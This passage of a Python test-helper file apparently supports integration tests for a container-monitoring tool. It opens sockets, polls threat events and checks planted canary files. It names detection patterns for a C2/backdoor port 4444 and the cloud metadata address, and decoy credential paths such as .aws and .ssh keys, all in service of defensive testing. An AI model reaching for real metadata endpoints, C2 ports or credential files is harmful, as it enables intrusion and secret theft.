            f"Expected proc_event threat for {pattern_name}, got events: {events}"
        )
        assert proc_events[0].get("level") == "high", (
            f"Expected HIGH for {pattern_name}, got: {proc_events[0].get('level')}"
        )


def coi_session_logs(container_name, tail=4000):
    """Tail of coi's session logs (~/.coi/logs/<container>*), for failure messages."""
    out = ""
    for log in sorted((Path.home() / ".coi" / "logs").glob(f"{container_name}*")):
        try:
            out += f"\n--- {log.name} ---\n" + log.read_text()[-tail:]
        except OSError:
            pass
    return out or "\n(no coi session logs)"


# A TCP connection stays in the socket table only while it is ESTABLISHED: one
# the firewall rejects (a blocked LAN host, the gateway) is reset at once, and
# only the nft monitor sees its SYN, on the FORWARD path. A connected UDP socket
# stays whatever the firewall does, and sends a datagram every second.
_HOLD_CONNECT = """
import errno, select, sys, time
from socket import SO_ERROR, SOL_SOCKET, SOCK_DGRAM, SOCK_STREAM, socket
udp = sys.argv[4] == "udp"
s = socket(type=SOCK_DGRAM if udp else SOCK_STREAM)
s.setblocking(False)
err = s.connect_ex((sys.argv[1], int(sys.argv[2])))
# 0 (UDP) and EINPROGRESS (TCP) are the expected non-blocking outcomes;
# anything else means this socket will never carry traffic.
if err not in (0, errno.EINPROGRESS):
    print(f"connect failed: {errno.errorcode.get(err, err)}", file=sys.stderr)
pending = err == errno.EINPROGRESS
for _ in range(int(sys.argv[3])):
    if udp:
        try:
            s.send(b"x")
        except OSError:
            pass
    elif pending:
        # SO_ERROR reads 0 while the connect is pending; the socket turning
        # writable says the outcome is in, and SO_ERROR then holds success (0)
        # or the peer error (refused, unreachable, timed out).
        if select.select([], [s], [], 0)[1]:
            pending = False
            err = s.getsockopt(SOL_SOCKET, SO_ERROR)
            if err:
                print(f"connect failed: {errno.errorcode.get(err, err)}", file=sys.stderr)
    time.sleep(1)
"""


def hold_connect(container_name, host, port, seconds=60, proto="tcp"):
    """Keep one TCP (or connected UDP) socket to host:port open from inside the
    container for the monitors to see. See _HOLD_CONNECT for when a TCP socket
    stays in the table."""
    return hold_script(container_name, _HOLD_CONNECT, host, str(port), str(seconds), proto)


def assert_established(container_name, holder, ip, port, timeout=15):
    """Fail unless holder is alive and its TCP connection to ip:port is
    ESTABLISHED in the container, so a "no threat" assertion has real traffic
    behind it."""
    assert_tcp_state(container_name, ip, port, "established", holder, timeout)


def assert_tcp_state(container_name, ip, port, state, holder=None, timeout=15):
    """Poll `ss` in the container until a TCP socket on ip:port is in state
    (an `ss` state filter: "established", "listening", ...); fail on timeout
    or when holder exits first. Failures quote the holder's and the `ss`
    exec's stderr, so they name their own cause."""
    out = ""
    err = ""
    ss_rc = 0
    deadline = time.monotonic() + timeout
    while time.monotonic() < deadline:
        if holder is not None:
            rc = holder.poll()
            if rc is not None:
                raise AssertionError(
                    f"the socket on {ip}:{port} exited ({rc}): "
                    f"{_holder_stderr(holder) or 'no stderr captured'}"
                )
        run = subprocess.run(
            ["incus", "exec", container_name, "--", "ss", "-tnH", "state", state],
            capture_output=True,
            text=True,
            timeout=10,
        )
        out = run.stdout
        err = run.stderr.strip()
        ss_rc = run.returncode
        if f"{ip}:{port}" in out.split():
            return
        time.sleep(1)
    held = _holder_stderr(holder) if holder is not None else ""
    if ss_rc:
        cause = f"ss exec failed ({ss_rc}): {err or 'no stderr captured'}"
    else:
        cause = f"sockets:\n{out}"
    raise AssertionError(
        f"no {state} socket on {ip}:{port}; {cause}" + (f"; holder: {held}" if held else "")
    )


def is_c2_port_threat(host, port=4444):
    """A threat about host:port, from the process monitor ("<ip>:<port>") or
    the nft monitor ("C2/backdoor port <port> to <ip>")."""
    return lambda e: (
        f"{host}:{port}" in e.get("description", "")
        or f"port {port} to {host}" in e.get("description", "")
    )


@contextlib.contextmanager
def monitored_shell(test_workspace, coi_binary, slot, config, extra_args=()):
    """Write config to ~/.coi/config.toml, start a monitored `coi shell` in
    slot, wait until Running and let the baseline settle. Yields
    (container_name, holders): processes appended to holders are terminated on
    exit. The shell is reaped, the container deleted and the config restored
    on every path, including a start failure."""
    config_path = Path.home() / ".coi" / "config.toml"
    backup = config_path.read_text() if config_path.exists() else None
    container_name = (
        get_container_name_from_workspace(test_workspace).rsplit("-", 1)[0] + f"-{slot}"
    )
    holders = []
    proc = None
    try:
        config_path.parent.mkdir(parents=True, exist_ok=True)
        config_path.write_text(config)
        _, proc = start_shell(test_workspace, coi_binary, slot, extra_args)
        yield container_name, holders
    finally:
        for h in holders:
            h.terminate()
        if proc is not None:
            reap_process(proc)
        try:
            cleanup_container(container_name, coi_binary)
        finally:
            # cleanup_container can raise (the delete times out); the config
            # must still be restored.
            if backup is not None:
                config_path.write_text(backup)
            elif config_path.exists():
                config_path.unlink()


def is_metadata_threat(event):
    """A threat about 169.254.169.254, from either network monitor (the nft one
    does not name the address)."""
    return "169.254.169.254" in event.get("description", "") or "metadata" in (
        event.get("title", "").lower()
    )


def wait_for_threats(container_name, match, max_wait=45, nft=False, action=None):
    """Poll the audit log until a threat event satisfies match; return those.
    nft as in get_threat_events. action, if given, runs before each poll
    (e.g. repeat an access the monitor may not watch yet)."""
    deadline = time.monotonic() + max_wait
    while time.monotonic() < deadline:
        if action is not None:
            action()
        found = [e for e in get_threat_events(container_name, nft) if match(e)]
        if found:
            return found
        time.sleep(2)
    return [e for e in get_threat_events(container_name, nft) if match(e)]


def wait_for_monitor_command_threats(coi_binary, container_name, destination, max_wait=45):
    """Run `coi monitor --format json` until it reports a threat about
    destination ("<ip>:<port>"); return those threats."""
    deadline = time.monotonic() + max_wait
    while True:
        result = subprocess.run(
            [coi_binary, "monitor", container_name, "--format", "json"],
            capture_output=True,
            text=True,
            timeout=60,
        )
        assert result.returncode == 0, f"coi monitor failed: {result.stderr}"
        threats = json.loads(result.stdout).get("threats") or []
        found = [t for t in threats if f"to {destination}: " in t.get("description", "")]
        if found or time.monotonic() >= deadline:
            return found
        time.sleep(2)


CANARY_PATHS = [
    "/home/code/password.txt",
    "/home/code/.aws/credentials.bak",
    "/home/code/.ssh/id_rsa_prod",
]

# Prints "<mode> <owner>:<group> <path>" and "<sha256>  <path>" per canary file
# that exists.
CANARY_PROBE = (
    f"for f in {' '.join(CANARY_PATHS)}; do "
    "if [ -e $f ]; then stat -c '%a %U:%G %n' $f; sha256sum $f; fi; done"
)


def canary_config(**monitoring):
    """Return a config with open network, monitoring on (alerts never pause or
    kill) and the given extra [monitoring] keys, as TOML literals."""
    extra = "".join(f"{k} = {v}\n" for k, v in monitoring.items())
    return (
        '[network]\nmode = "open"\n\n[monitoring]\nenabled = true\n'
        f"auto_pause_on_high = false\nauto_kill_on_critical = false\n{extra}"
    )


def recorded_canaries(container_name):
    """Return {path: sha256} of the canary files coi recorded on the container."""
    value = container_config_get(container_name, "user.coi.canaries")
    assert value is not None, f"cannot read the config of {container_name}"
    return {c["path"]: c["sha256"] for c in json.loads(value or "[]")}


def wait_for_recorded_canaries(container_name, timeout=90, poll_interval=0.5):
    """Poll recorded_canaries until it is not empty and return it. The record is
    the last step of planting, so the files are there by then."""
    deadline = time.monotonic() + timeout
    while time.monotonic() < deadline:
        recorded = recorded_canaries(container_name)
        if recorded:
            return recorded
        time.sleep(poll_interval)
    raise AssertionError(f"no canary files recorded on {container_name} within {timeout}s")


def probed_canary_hashes(output):
    """Return {path: sha256} from CANARY_PROBE's output."""
    return {p: h for h, p in re.findall(r"^([0-9a-f]{64})  (\S+)$", output, re.MULTILINE)}
